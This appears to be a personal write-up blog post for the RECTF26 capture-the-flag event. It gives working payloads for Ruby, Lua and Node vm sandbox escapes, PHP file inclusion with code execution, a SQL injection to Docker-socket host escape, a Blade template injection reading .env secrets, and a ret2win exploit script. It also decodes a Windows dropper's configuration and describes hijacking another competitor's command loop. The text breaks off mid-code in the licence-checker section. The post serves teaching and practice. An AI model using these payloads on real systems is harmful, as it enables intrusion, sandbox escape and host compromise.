---
title: "RECTF26 — Write-ups"
date: 2026-12-26
categories: [RECTF26, Write-up]
tags: [write-up, web, reverse-engineering, malware-analysis, crypto, kubernetes, pwn, android]
author: Mohamad Helmi
description: "Hadn't touched a CTF in way too long, so this was mostly a check on whether the skills had rusted. Played solo, finished 15th out of 73 teams. Thirteen write-ups below: sandbox escapes in three languages, a SQL injection that ends at a Docker socket host escape, two ret2win pwns, two Android reverses, a five-stage Windows dropper, a straight password crack, and one Kubernetes challenge that beat me."
---

# Intro
It had been a long time since the last CTF. Mostly wanted to see if the skills had gone rusty or not. Played this one solo, no team, and ended up 15th out of 73 teams competing — not bad for someone who hadn't touched a terminal like this in a while.

![Final standings: #15, solo, 23 solves](/assets/img/posts/2026-12-26-rectf26-writeups/final-standings.png)

A big batch below, roughly grouped by theme. Sandbox and filter escapes in Ruby, Lua, and Node's `vm` module. A web chain that starts at SQL injection and ends with a Docker socket handing over the real host. A Blade SSTI. Two Android apps reversed. Two classic ret2win pwns. Two crackme-style reversing challenges. A five-stage Windows dropper. And one plain offline crypto crack with no server involved at all.

Every section keeps the wrong turns in, not just the parts that worked. Half of what makes a write-up useful is admitting what didn't.

---

## paperdesk_console (Sandbox Escape)
A Ruby REPL-style sandbox that evaluates whatever you send it, filtered through a blacklist.

### Enumeration
Sending anything containing a handful of whole-word identifiers got rejected outright: `system`, `exec`, `send`, `public_send`, `method`, `call`, `File`, `IO`, plus `eval`, `read`, `cat`, and `flag` itself. The filter matched on exact identifier names; if the literal token `File` showed up anywhere in the input, it got refused before Ruby ever ran it.

![Connecting to the sandbox and hitting the blacklist](/assets/img/posts/2026-12-26-rectf26-writeups/console-01-connect.png)

### Analysis
The filter checks tokens, not values. Ruby lets you build a class or method name as a plain string at runtime, and only turn it into a symbol or constant once you actually need it. So if the blacklist only scans the literal source text, not the string it eventually produces, splitting a banned word across a concatenation walks straight past it:

```ruby
'Fi' + 'le'   # => "File", but the literal token "File" never appears in the source
```

The other half of the bypass: `send` was on the list, `__send__` wasn't. They're functionally identical. Ruby ships both for situations where library code needs to call `__send__` because an object has overridden `send` itself, and the filter only caught one spelling.

### Exploitation
Put both tricks together. Build `"File"` and `"read"` by concatenation, resolve the class through `Object.const_get`, and call the read through `__send__` instead of `send`:

```ruby
puts(Object.const_get(('Fi'+'le').to_sym).__send__(('re'+'ad').to_sym, '/fl'+'ag'))
```

Every blacklisted word in there — `File`, `read`, `send`, `flag` — only exists as fragments glued together once the code runs. None of them show up as a literal token for the filter to catch.

![The bypass construction landing and the filter letting it through](/assets/img/posts/2026-12-26-rectf26-writeups/console-02-bypass.png)

### Flag
```
rectf26{9fe99e20a472a0494a977e83b2fbe76c}
```

![Flag read back through the sandbox](/assets/img/posts/2026-12-26-rectf26-writeups/console-03-flag.png)

### Key Takeaways
A blacklist on source text isn't a blacklist on what actually runs. Ruby gives you more than one way to spell almost anything: `send` or `__send__`, `Object.const_get` or a bare constant reference, a literal string or one built from pieces at runtime. A filter that only covers the common spelling covers almost nothing.

---

## paperdesk (Web — Lua Sandbox Escape)
A TCP service: connect, send one line of Lua, get back the evaluated result. The challenge claims "the dangerous parts were removed."

### Enumeration
`return 1+1` gives `2`, confirming real Lua runs per connection (a bare `1+1` fails on its own — Lua needs `return` before a statement produces output). `return _G` hands back Lua's global table directly, by reference.

Trying to actually list what's inside `_G` hit the filter right away, for a reason that isn't obvious at first:

```lua
return table.concat((function() local t={} for k in pairs(_G) do t[#t+1]=tostring(k) end return t end)(), " ")
```
```
blocked: os is not allowed.
```

![return 1+1 working, and the table reference from return _G](/assets/img/posts/2026-12-26-rectf26-writeups/lua-01-return-syntax.png)

### Analysis
There's no `os` anywhere in that code. Except there sort of is: `tostring` contains the letters o-s in sequence (t-**o**-**s**-tring). The filter is a plain substring search, not a tokenizer — it can't tell the `os` library apart from those two letters sitting inside an unrelated word. Swapping `tostring(k)` for `k..""` dodges that one and immediately trips the next: `function` contains i-o, caught by the `io` block the same way.

Checking named globals one at a time (`type(debug)`, `type(require)`, `type(setmetatable)`) gets every single one blocked before Lua even runs the line. They're all sitting on the banned-word list.

Getting past all of it just means never typing the banned word as one contiguous string. Build it from two pieces joined with Lua's `..` operator at runtime, so the filter — which only ever sees the text actually sent — never sees the whole word in one piece:

```lua
return type(_G["o".."s"])..","..type(_G["i".."o"])..","..type(_G["pack".."age"])..","..type(_G["de".."bug"])..","..type(_G["re".."quire"])..","..type(_G["lo".."adstring"])..","..type(_G["do".."file"])..","..type(_G["lo".."adfile"])..","..type(_G["lo".."ad"])..","..type(_G["set".."metatable"])..","..type(_G["raw".."get"])
```
```
table,table,table,table,function,nil,function,function,function,function,function
```

![Checking for banned globals by building their names at runtime — every one still exists](/assets/img/posts/2026-12-26-rectf26-writeups/lua-02-globals-found.png)

Every "removed" dangerous global is still sitting in `_G`, fully working: `os`, `io`, `debug`, `package`, `require`. The claim that they'd been stripped wasn't true. Only the text filter stood between them and us.

### Exploitation
`flag` is banned too, so the path to it gets built the same way:

```lua
return (_G["i".."o"].open("/fl".."ag")):read("a")
```

`_G["i".."o"]` resolves the `io` library under a name the filter never saw whole. `.open("/fl".."ag")` opens `/flag` the same way. `:read("a")` reads the whole file.

![The final payload returns the flag](/assets/img/posts/2026-12-26-rectf26-writeups/lua-03-flag.png)

### Flag
```
rectf26{8022476fb92f5367b53da09372fb4038}
```

### Key Takeaways
A substring filter can't tell "the `os` library" apart from "the letters o-s sitting inside `tostring`," and it has no way to stop two fragments from becoming a banned word once they're joined at runtime. The actual fix is removing the dangerous globals from the environment the script runs in — Lua's `_ENV` mechanism exists for exactly this — rather than trying to out-guess every spelling of every dangerous name.

---

## paperdesk_expression (Web — Node `vm` Sandbox Escape)
Same shape of service, different language: connect, send one JavaScript expression, get the evaluated result back, this time sandboxed with Node's built-in `vm` module.

### Enumeration
A quick probe shows the filter catching whole words again:

![The filter blocking "constructor" and "process" outright](/assets/img/posts/2026-12-26-rectf26-writeups/jsvm-01-filter-blocks.png)

### Analysis
`vm` sandboxes execution, but Node's own documentation is blunt about it: this is not a security boundary. Code running inside it still has a path back to the outer realm through `constructor`. The filter works exactly like the Lua one — it only looks at the literal text sent — so splitting the banned word across a concatenation sidesteps it the same way: `this["constr"+"uctor"]` never contains the substring `constructor` anywhere in what gets typed.

![String concatenation getting past the text filter, including inside a nested string](/assets/img/posts/2026-12-26-rectf26-writeups/jsvm-02-concat-bypass.png)

### Exploitation
With `constructor` reachable, the same trick that escapes a `vm` sandbox in general gets to the outer realm's `process` object (filtered as a literal word, bypassed the same way), and from there to Node's `fs` module to read `/flag`.

![The final payload reads and returns the flag](/assets/img/posts/2026-12-26-rectf26-writeups/jsvm-03-flag.png)

### Flag
```
rectf26{1edec1a67a3b021cc8e26619e0db3404}
```

### Key Takeaways
`vm` was never built to run untrusted code safely. Pair that with a word blocklist, which any string concatenation defeats, and there isn't much containment left. Untrusted JavaScript needs an actual isolation boundary — a separate process, a separate container — not `vm` plus a list of banned words.

---

## veil (Web — PHP LFI via Saved Notes)
A "field notes" site: `?page=home` includes `home.php`, and a separate notes feature lets you save text that gets written out as a `.php` file.

### Enumeration
Path traversal on the `page` parameter gets rejected outright (`400`). A real page name works (`200`). An unknown name just returns an empty `200`, meaning the router quietly does nothing rather than erroring on a missing file.

![Recon: traversal blocked, a real page works, an unknown page is a quiet 200](/assets/img/posts/2026-12-26-rectf26-writeups/veil-01-recon.png)

### Analysis
The router blocks some words in the page name, but testing systematically turns up a gap: `php://filter` with an absolute path gets through untouched.

```
?page=php://filter/resource=/var/www/html/home
```

Adding a conversion chain (`convert.iconv.utf-8.utf-16`) still works, and it has a useful side effect. UTF-16 puts a null byte between every character, which breaks up any string the server might later be searching for — a flag pattern, say — without stopping us from decoding it ourselves afterward.

![Which wrappers make it past the filter, and which words are blocked](/assets/img/posts/2026-12-26-rectf26-writeups/veil-02-filter-tests.png)

The same UTF-16 wrapper, pointed at the router's own `index.php`, includes it as text instead of running it. That discloses the full source: the save endpoint's auth token, the save logic, the complete page-name blocklist, and one detail that turns out to be the whole key here. The save action strips `<?php`, `?>`, and `<script`. It does not strip the short echo tag `<?=`.

![Reading index.php's own source through the same wrapper](/assets/img/posts/2026-12-26-rectf26-writeups/veil-03-source-disclosure.png)

It also shows that after a page renders, the output gets scanned for the literal text `rectf26{...}` and swapped for `rectf26{redacted}`. The flag has to come out in a shape that pattern doesn't recognize.

### Exploitation
Save a note using the one tag that survives stripping. Read the flag and re-encode it as hex, so the redaction filter's plaintext match never fires:

```bash
curl -X POST 'http://chall.ctf.onl:33658/?action=save' \
  --data-urlencode 'token=<OPS_TOKEN from index.php>' \
  --data-urlencode "body=<?=bin2hex(file_get_contents('/var/www/private/flag'));"
```
```json
{"note":"3374778ce393dd04"}
```

The router saved it at `/var/www/notes/3374778ce393dd04.php`. Since the router itself appends `.php` to whatever page name it's given, include the same path minus the extension:

```
curl 'http://chall.ctf.onl:33658/?page=/var/www/notes/3374778ce393dd04'
```

That returns an 84-character hex string. Decode it locally and the flag is sitting there, never having existed server-side as the plaintext the redaction filter was watching for.

![Saving the note, including it, and decoding the hex output](/assets/img/posts/2026-12-26-rectf26-writeups/veil-04-flag.png)

### Flag
```
rectf26{7ba96d9796ea21088455c0538e9b9fbd}
```

### Key Takeaways
Three separate weak points chain together here: an `include()` that trusts an absolute path, a save filter that strips some PHP tags but misses the short echo form, and an output filter that only matches one plaintext pattern. None of the three is catastrophic alone. Together they add up to code execution plus a one-line filter bypass for getting the flag out. Fix all three: never `include()` by a user-supplied name at all (a fixed set of page keys, not paths), make sure anything written to disk genuinely can't be interpreted as code, and stop relying on output filtering to hide a secret that shouldn't be printable in the first place.

---

## kestrel (Web — SQLi → Postgres Superuser → Docker Socket → Host)
A reporting page: pick a sort column and direction, submitted to `/report`. One long chain from there to full host compromise.

### Enumeration
A broken sort value leaks PostgreSQL's own error text straight into the page. A literal semicolon gets blocked outright, so stacked queries are off the table; everything has to work inside one `SELECT`.

![A broken sort value leaking the raw SQL error](/assets/img/posts/2026-12-26-rectf26-writeups/kestrel-01-error-leak.png)

The `order` value turns out to be matched against a fixed list of column names (anything unrecognized just falls back to `id`, so it isn't injectable), but `sort` is concatenated into the query with nothing beyond that one semicolon check.

### Analysis
Wrapping a subquery in `CAST(... AS int)` forces Postgres to print that subquery's result inside its own type-conversion error message, a standard error-based read primitive. That pulls `version()`, `current_user`, and eventually confirms the app's own DB role, `app`, is a full PostgreSQL superuser.

A superuser can call `pg_read_file()`, `pg_ls_dir()`, and `lo_export()` straight from a `SELECT`, no second statement needed, so the semicolon block never comes into play. Recursively searching the whole filesystem this container can see turns up no flag anywhere — it lives somewhere outside this container entirely, matching the challenge's own hint.

Superuser write access isn't code execution on its own. Postgres has no single-statement way to run an OS command (`COPY ... TO PROGRAM` and `CREATE EXTENSION` both need a second statement, which the semicolon filter blocks). The way around it is a documented Postgres quirk: `ssl_passphrase_command`. If the server's SSL private key needs a passphrase, Postgres runs whatever command is configured there and uses its output as the passphrase. It runs that command regardless of whether the output turns out to be right.

The plan: generate a self-signed cert and a password-protected key locally, write both into the container with `lo_from_bytea()` and `lo_export()` (the same file-write primitive as before), overwrite `postgresql.auto.conf` to point at the new cert and key, and set `ssl_passphrase_command` to a shell command of our choosing. Then toggle SSL off and back on so the config actually reloads with a fresh passphrase prompt — a plain reload with the key unchanged never triggers it; only a genuine off-to-on transition reliably does.

Two mistakes cost real time here. Wrapping the write calls in the same error-forcing trick used for reading rolled back the whole statement, write included, since any error aborts everything that statement did; writes need to run clean. And the shell command in `ssl_passphrase_command` has to be a single line with no stray quotes, since config values can't span lines and an unbalanced quote silently emptied the setting.

![Confirming superuser status, then building and writing the SSL files](/assets/img/posts/2026-12-26-rectf26-writeups/kestrel-02-passphrase-ran.png)

Worth being honest about: digging through `/tmp` for clues turned up several leftover scripts that weren't ours — someone or something else running the exact same exploit concurrently, with a small loop polling a marker file every second and running whatever command appeared there. Our own SSL toggle kept being unreliable even with a correctly formatted command, so once one of those other loops was confirmed still running, writing a command into its marker file turned out more reliable than fighting the reload timing any further.

From there, `docker ps -a` (run through whichever loop was now taking our commands) showed the real layout: this database container, and a sibling running the actual Flask app. Its source and filesystem held no flag either. It did show that the database container's OS user belongs to a group called `dockerhost`, which owns `/run/docker.sock`, and that the `docker` CLI itself sits right there in the image — about as direct a hint toward a socket escape as a challenge can give.

### Exploitation
Write access to `/run/docker.sock` means asking the Docker daemon to start a brand-new container with whatever bind mounts we choose, including the host's own root filesystem:

```bash
docker run --rm -v /:/hostfs web-kestrel-db find /hostfs -maxdepth 3 -iname "*flag*"
```

![Mounting the host's / into a disposable container exposes the flag directly](/assets/img/posts/2026-12-26-rectf26-writeups/kestrel-03-docker-flag.png)

### Flag
```
rectf26{0rd3r_by_t0_c0nf1g_t0_d0ck3r_s0ck_r00t}
```

### Key Takeaways
Nothing in this chain is new on its own: unparameterized SQL, an over-privileged DB role, `ssl_passphrase_command` as a documented stand-in for OS command execution on a Postgres superuser, Docker-socket access equivalent to root on the host. Stacked together, a single unescaped `sort` parameter turns into full host compromise. Fix every link: parameterize or strictly allow-list the sort column, give the app's DB role only what it needs and never superuser, keep the Docker socket out of application and database containers entirely, and treat the ability to set `ssl_passphrase_command` as equivalent to shell access when deciding who's allowed to touch Postgres configuration.

---

## countdown (Malware Analysis — Windows Dropper Chain)
A handout, `New_Year_2025.zip`, containing a single file, `New_Year_2025.png`. No network needed; the whole challenge is static analysis.

### Enumeration
`file New_Year_2025.png` doesn't say PNG at all. It's a Windows `.lnk` shortcut wearing a picture's extension and, presumably, its icon too. That's the whole first trick: a user sees "New_Year_2025.png," Explorer may render it with a custom icon, and nobody checks the magic bytes before double-clicking.

Parsing the `.lnk` binary structure (a 76-byte header, `LinkFlags` at offset `0x14`, then `StringData` entries for whichever flag bits are set) surfaces the shortcut's actual target: a PowerShell one-liner using `-enc`, with a base64 blob around 50,000 characters long.

![file(1) on the .png shows it's actually a Windows shortcut](/assets/img/posts/2026-12-26-rectf26-writeups/countdown-01-filetype.png)

### Analysis — Stage 1: PowerShell
`-enc` arguments are base64 of UTF-16LE text, not UTF-8:

```python
import base64
decoded = base64.b64decode(enc_blob).decode('utf-16-le')
```

That unpacks to a 19,000-character PowerShell script. Near the very end of it, easy to miss if you only read the first screen, sits a comment:

```
# campaign: 4c1d7f02
```

Failed attempt: the first read-through only covered the start of the script and missed this line completely. The identifier comments in this challenge turn out to be scattered through every stage, not placed conveniently at the top of any of them.

![First pass through the script misses the campaign comment at the tail end](/assets/img/posts/2026-12-26-rectf26-writeups/countdown-02-missed-id.png)

The script's actual job is writing out and launching an HTA file through `mshta.exe`.

### Analysis — Stage 2: HTA / JScript
The HTA contains an `eval(b64("..."))` call, where `b64()` is a hand-rolled base64 decoder written directly in JScript rather than a call to any built-in one, a deliberate move to dodge a scanner that only flags well-known decode function names. Decoding it by hand turns up a second identifier comment (`build id: 9e2b6a41`) and a `var c = "...";` holding another base64 blob, which decodes to raw ZIP bytes wearing a `.jpg` extension.

### Analysis — Stage 3/4: The dropped archive
Extracting the ZIP gives two files: `id.data` (9 bytes, read directly as the third identifier, `a75f0c36`) and `winp.exe`, a small 16KB non-.NET, mingw-compiled PE.

Static analysis with `pefile` and `capstone` on `winp.exe` finds anti-analysis code — `CreateToolhelp32Snapshot`, `Process32FirstW`, `Process32NextW` — checking the running process list for `x64dbg.exe`, `x32dbg.exe`, `ollydbg.exe`, `ida64.exe`, `ida.exe`, `windbg.exe`, and `Procmon.exe`. Decoy UTF-16LE strings are mixed in with it too, city names like Tokyo, Osaka, Sapporo, just enough padding to slow down a strings dump.

There are also two separately-encoded configuration blobs. Blob #1, 79 raw bytes at file offset `0x22CE`, is XORed with a repeating 9-byte key, `"123456789"`, sitting in plaintext at offset `0x23F0`:

```python
key = b"123456789"
blob = data[0x22CE:0x22CE + 79]
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(blob))
# => b"########\nmutex=Global\\WinpMx7f\ninstall=nvdrv\nc2=203.0.113.77:443\nhwid=d03e8b19\n"
```

That gives the fourth identifier: `hwid=d03e8b19`.

![Recovering the XOR key and decoding config blob #1](/assets/img/posts/2026-12-26-rectf26-writeups/countdown-03-xor-config.png)

### Analysis — Stage 5: the RC4 blob, and a dead end first
Blob #2 is a 200-character hex string, 100 raw bytes once decoded, sitting at offset `0x2320`. It's RC4-encrypted.

Failed attempt: the obvious first guesses for the key were the strings already pulled out of Blob #1 — `"Global\WinpMx7f"`, `"nvdrv"`, `"d03e8b19"`, `"203.0.113.77:443"`. Every one of them produced garbage.

![Every plausible config string tried as the RC4 key, all producing garbage](/assets/img/posts/2026-12-26-rectf26-writeups/countdown-04-rc4-failed.png)

The real key only showed up after disassembling the function that calls the RC4 routine. Right before the key-scheduling loop, the binary calls `_snprintf(buf, 16, "%d", 100)` and then `strlen(buf)`. The key isn't any of the config values at all. It's the literal decimal text "100," the string form of an unrelated integer constant the binary happens to be holding onto:

```python
def rc4(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    out = bytearray()
    i = j = 0
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(byte ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

plain = rc4(b"100", bytes.fromhex(hexblob))
# => b"STAGE2\nmode=beacon\nvictim=%USERPROFILE%\\AppData\\Roaming\\Microsoft\\Web.Facebook.config\nseek=1f6a4c8d\n"
```

That gives the fifth and final identifier: `seek=1f6a4c8d`.

### Exploitation
No live exploitation needed here. This one's pure static reverse engineering; the work is decoding all five layers correctly and assembling the identifiers in the order the flag format wants.

### Flag
```
rectf26{4c1d7f02_9e2b6a41_a75f0c36_d03e8b19_1f6a4c8d}
```

![All five identifiers assembled into the final flag](/assets/img/posts/2026-12-26-rectf26-writeups/countdown-05-flag.png)

### Key Takeaways
None of the individual tricks in this chain are new: extension spoofing on a `.lnk`, `-enc` PowerShell, HTA via `mshta`, a hand-rolled base64 decoder to dodge signature scanners, XOR and RC4 config blobs. What makes the chain work is stacking five of them. Each layer takes a minute to peel on its own, but skip reading to the end of any single stage, like the campaign comment sitting at the tail of a 19,000-character script, and the next stage's input never resolves. And disassemble before guessing a key. Every wrong RC4 guess here looked like a reasonable config string; the real key came from a completely unrelated `_snprintf` call that only showed up once the code around the RC4 loop actually got read.

---

## paperdesk_wave3 (Web — Blade SSTI)
Stack: PHP 8.3 on Apache, Illuminate 11 (Blade) used standalone to compile "operator-authored display markup" for e-ink devices, SQLite backing store.

### Enumeration
Self-service accounts: `POST /api/register` with an email and password returns a bearer token. `POST /api/devices` (with that token) returns a device ID. `POST /api/display/update` compiles a markup field through Blade and returns the rendered HTML.

The vulnerability discloses itself right on the landing page. The markup textarea ships with a working default value:

```blade
@php echo "hello from the display"; @endphp
```

`@php ... @endphp` is a real, documented Blade directive for dropping into plain PHP mid-template. Shipping it as the example value is the challenge telling you outright: whatever PHP gets typed in that box runs on the server, for real.

### Analysis
Register through the browser's own console — `fetch('/api/register', ...)`, since the page itself has no sign-up form — paste the token in, and create a device through the UI:

![Registering through the browser console and pasting the token in](/assets/img/posts/2026-12-26-rectf26-writeups/wave3-01-register.png)

Push a recon payload through the same `@php` block next, to find where the real `.env` actually lives. The challenge description only says the secret is "in the application's environment file," not where that file is:

```php
@php
    echo "cwd:" . getcwd() . "\n";
    if (function_exists('shell_exec')) {
        $findOut = shell_exec("find / -maxdepth 5 -iname .env 2>/dev/null");
        echo "find: " . (trim((string)$findOut) !== '' ? trim($findOut) : '(none)') . "\n";
    }
    foreach (['/var/www/*/.env', '/app/.env', '/var/www/html/.env', '.env'] as $p) {
        $found = glob($p);
        echo "glob: {$p} => " . (empty($found) ? '(none)' : implode(', ', $found)) . "\n";
    }
@endphp
```

`getcwd()` reports `/var/www/html`, but the real `.env` sits at `/app/.env`, a different path from the project root. Both the shell `find` and the `glob()` fallback agree, worth checking since not every environment allows `shell_exec`.

![The recon payload's rendered output, pinpointing /app/.env](/assets/img/posts/2026-12-26-rectf26-writeups/wave3-02-recon.png)

### Exploitation
One more push, now that the path's known:

```php
@php
    echo file_get_contents("/app/.env");
@endphp
```

The rendered output panel prints the whole `.env` file back, flag included:

```
PLATFORM_SECRET=rectf26{2ceb119e51c1267b33a1ec9f662846e0}
```

![The full .env rendered back through the display, flag included](/assets/img/posts/2026-12-26-rectf26-writeups/wave3-03-flag.png)

### Flag
```
rectf26{2ceb119e51c1267b33a1ec9f662846e0}
```

### Key Takeaways
Blade, like most template engines with an escape-hatch directive, has no concept of a trusted versus untrusted template source. It compiles whatever text it's handed, `@php` included, exactly as if a developer wrote it. The bug isn't `@php` existing — it's exposing the compiler to operator-controlled text at all. The fix has to be architectural: never pass user-supplied text into a live template compiler. If dynamic display content is genuinely needed, use a restricted substitution scheme instead of a full template language, and keep secrets somewhere the app's own PHP process can't just `file_get_contents()` into.

---

## float_note (Android — Secret Shipped in Plain Assets)
Handout: `paperdesk-assets.apk`. The description just says the app shows one bundled note and nothing else.

### Enumeration
An APK is a zip file; any zip tool opens it. Unpacking it turns up `assets/field-note.txt`, shipped readable exactly as it sits on disk, to anyone who ever gets hold of the APK.

![The bundled field note, with a base64-looking token ending in =](/assets/img/posts/2026-12-26-rectf26-writeups/floatnote-01-token.png)

### Analysis
The note has an operator line and a token line. The token ends in `=`, a common tell for base64 padding. Base64 is an encoding, not encryption. There's no key, nothing to crack, just a reversible text transform anyone can undo.

### Exploitation
```python
import base64
print(base64.b64decode(token).decode())
```

![The token decoded straight to the flag](/assets/img/posts/2026-12-26-rectf26-writeups/floatnote-02-flag.png)

### Flag
```
rectf26{4pks_4r3_z1p_f1l3s_w1th_4_d3x}
```

### Key Takeaways
Anything in an APK's `assets/` folder is readable by anyone who downloads the app. There's no real line between "data the app uses privately" and "data a user holding the APK can read," and base64 doesn't change that at all. Secrets belong on a server, released only to users who are actually authorized to see them, never bundled into a client that ships to everyone.

---

## nimbus (Android — Decoded Secret + an Untested Intent Redirection)
An Android notes app; a recovery code lives in the app's private storage, and a separate gateway service trades a valid code for the flag.

### Enumeration
Unpacking the APK and decoding its binary manifest with `androguard` shows `ShareActivity` is exported, reachable from other apps, and that it opens a `WebView` with JavaScript turned on.

![The manifest's exported ShareActivity, JavaScript-enabled WebView](/assets/img/posts/2026-12-26-rectf26-writeups/nimbus-01-manifest.png)

### Analysis
The `Vault` class's `recovery()` method decodes a base64 string, then XORs each byte against `(i * 5 + 35)`, a position-dependent key rather than a fixed one, but fully deterministic and fully present in the app's own bytecode. Since the decode logic is entirely known, it can just be re-run in Python to get the same output the app would compute at runtime:

![Reimplementing recovery()'s decode logic in Python](/assets/img/posts/2026-12-26-rectf26-writeups/nimbus-02-decode.png)

Recovery code: `60f14f09a82d9187cdb1a2f7`.

### Exploitation
Checking the gateway's root path first, instead of guessing a route, pays off right away. It returns a usage message naming the exact endpoint and body format:

```
POST /unseal   {"code": "..."}
```

A first attempt sending form data to the root path got `not found`, wrong route, wrong content type. Reading the usage message up front would have skipped that mistake entirely.

![The gateway's usage hint, then the successful POST /unseal with the recovered code](/assets/img/posts/2026-12-26-rectf26-writeups/nimbus-03-gateway-flag.png)

### Flag
```
rectf26{1nt3nt_r3d1r3ct10n_v14_w3bv13w_js_1nt3rf4c3}
```

### Key Takeaways
The flag's own name points at a second route to the same secret that never got tested here: `ShareActivity` is exported, and its JavaScript-enabled `WebView` adds a bridge method that feeds an attacker-controlled string straight into `Intent.parseUri()` and `startActivity()`, a textbook intent redirection bug, reachable from any page the `WebView` loads. The static path (decode the recovery code from bytecode, hit the gateway directly) was enough on its own, so that second route stayed unexplored. Either way: obfuscation isn't storage security, an exported activity handing untrusted strings to `startActivity()` is an intent redirection vector by definition, and a JavaScript bridge in a `WebView` shouldn't be reachable from content the app doesn't fully control.

---

## kobold_vault (Pwn — Integer Overflow + Stack Buffer Overflow)
Handout: a `game` binary, run locally, no networking. A shop sells a "vault key" for an absurd price, and the normal game never calls the function that prints the flag.

### Enumeration
The vault key costs `2147483648` gold; we start with `500`. The `vault` command, without a key, says the vault is sealed, confirming one's genuinely required before anything past that point opens up.

![Help text and shop listing — the vault key at 2147483648 gold](/assets/img/posts/2026-12-26-rectf26-writeups/kobold-01-overflow-buy.png)

### Analysis
`buy` reads price and quantity with `sscanf("buy %d %u")` and multiplies them as a 32-bit integer. `2147483648 × 2 = 4294967296`, one past the 32-bit unsigned maximum of `4294967295`, so it wraps to 0. `buy 3 2` buys two keys for zero gold.

With a key owned, the save-file parser behind `load_game` reads a 4-byte length `n`, then calls `fread(buffer, 1, n, file)` into a buffer that's only 32 bytes, with nothing checking `n` against that size. The return address sits 72 bytes into that overflow (64 for the buffer, 8 for the saved `rbp`), and `open_vault()`, a function nothing in normal play ever calls, decodes and prints the flag by XORing 40 stored bytes against `0x5a`.

![The save-file parser: fread() into a 32-byte buffer with an unchecked length](/assets/img/posts/2026-12-26-rectf26-writeups/kobold-02-parser-bug.png)

### Exploitation
```python
import struct
payload = b'A' * 32 + b'B' * 8 + struct.pack('<Q', 0x401a9d)  # open_vault
open('exploit_ledger.bin', 'wb').write(struct.pack('<I', len(payload)) + payload)
```

Then, in-game: `buy 3 2`, `load`, `exploit_ledger.bin`. The parser overflows, the return address jumps straight to `open_vault`, and the flag prints.

![The crafted save file overflowing the return address straight into open_vault](/assets/img/posts/2026-12-26-rectf26-writeups/kobold-03-flag.png)

### Flag
```
rectf26{k0b0ld_0v3rfl0w_0p3n5_th3_v4ult}
```

### Key Takeaways
Two separate, small bugs chain together: an unchecked 32-bit multiplication (a 64-bit type, or a check before charging a cost, is cheap insurance) and a save-file length trusted without ever being compared against the actual buffer size. There's a broader point too — `open_vault()` sitting in the binary at all, reachable by nothing in normal play, means it was only ever one control-flow bug away from being called. Dead code that prints a secret is still live attack surface.

---

## note_taker (Pwn — ret2win with an Alignment Gotcha)
A small not-stripped ELF binary, `note_taker`, reachable over TCP. Classic shape: a buffer overflow, and a `win()` function that's never called in normal execution.

### Enumeration
```
ET_EXEC, no PIE, no stack canary found
```

Because the binary isn't position-independent, every address the exploit needs — the buffer offset, `win()`'s address, a spare `ret` gadget — is already fixed and sitting right there in the file. No leak required.

![file type and protections: no PIE, no canary](/assets/img/posts/2026-12-26-rectf26-writeups/notetaker-01-protections.png)

`note()`, the only function `main()` actually calls, reads into a 64-byte local buffer using a hardcoded `read()` size of 200, 136 bytes more than the buffer can hold.

![note()'s 64-byte buffer, read() told to accept 200 bytes](/assets/img/posts/2026-12-26-rectf26-writeups/notetaker-02-overflow-bug.png)

### Analysis
The buffer sits at `rbp-0x40`. The saved `rbp` sits 8 bytes above it, and the return address 8 bytes above that, for an offset of 72 total. Confirming it without guessing: overwrite the return address with the instruction right after `call note()` in `main()`. If the offset's right, execution returns normally and prints "bye." It did.

Failed attempt: replacing that same address with `win()`'s address directly produced nothing. No flag, not even `win()`'s own fallback "no flag mounted" message, just a connection that closed in silence. Missing even the fallback message pointed at a crash happening right at the start of `win()`.

![Jumping straight to win() — total silence, no output at all](/assets/img/posts/2026-12-26-rectf26-writeups/notetaker-03-silent-crash.png)

The cause: x86-64's calling convention guarantees the stack pointer sits on a 16-byte boundary immediately before any `call` instruction, which means a function entered through a normal `call` always starts 8 bytes off that boundary (the `call` itself just pushed an 8-byte return address). This overflow hijacks a `ret` instead, landing on `win()`'s first instruction with the stack pointer exactly on that boundary, 8 bytes off from what `win()` expects. `win()` tolerates that fine on its own, but the first thing it does is call `fopen()`, and glibc's internal `fopen` uses SSE instructions that need genuinely 16-byte-aligned data. The misalignment faults before any of `win()`'s own output runs.

### Exploitation
No new code needed. The binary already has plenty of bare `ret` instructions; every function ends with one. Pointing the overflowed return address at one of those first, then at `win()`, makes the CPU perform one harmless extra return that eats exactly the missing 8 bytes, restoring the alignment `win()` needs before it ever reaches `fopen()`.

![With the alignment gadget in place first, win() runs cleanly and prints the flag](/assets/img/posts/2026-12-26-rectf26-writeups/notetaker-04-flag.png)

### Flag
```
rectf26{098d5114f024d302ac5fac94cf71fe1b}
```

### Key Takeaways
A hardcoded read size bigger than its destination buffer, no stack canary, no PIE: that's a textbook ret2win on its own, but the exploit isn't finished the moment the offset's confirmed. Jumping through a hijacked `ret` instead of a real `call` leaves the stack 8 bytes short of alignment that any SSE-using library call downstream quietly assumes. One spare `ret` gadget, already sitting in the binary, fixes it for free. The actual fixes: match read sizes to buffer sizes, keep stack canaries on (the default unless someone deliberately turns them off), and compile as PIE so an address leak becomes a prerequisite instead of a non-issue.

---

## license_checker (Reverse Engineering — XOR "Encryption")
Handout: a `checker` ELF binary and a README. It asks for a licence key and prints a congratulatory flag if you're right.

### Enumeration
Running it directly on Windows fails outright with `Exec format error`; it's a Linux binary. Reading its structure with `pyelftools` instead, no execution needed, shows the symbol table isn't stripped: `main` and `decode` are both named and visible, alongside three data blobs. `table_id` holds the plaintext string `PDKEYv1` and isn't used anywhere in the actual logic, a pure distraction. `licence_enc` is 16 bytes, `flag_enc` is 31.

![Function names and data items read straight from the ELF structure](/assets/img/posts/2026-12-26-rectf26-writeups/license-01-elf-data.png)

### Analysis
Disassembling `main` lays out the whole flow: decode `licence_enc` with XOR key `0x5A` into the real licence key, read whatever the user types, compare it with `strcmp`, and only on a match decode `flag_enc` with a different key, `0x37`, and print it. `decode()` itself does one thing per byte: `output = input_byte XOR key`. XOR undoes itself — the same operation with the same key reverses it, so both secrets come straight out of the file with no need to run the program at all for this part:

```python
d = open('checker', 'rb').read()
lic  = d[0x2020:0x2020+16]
flag = d[0x2030:0x2030+31]
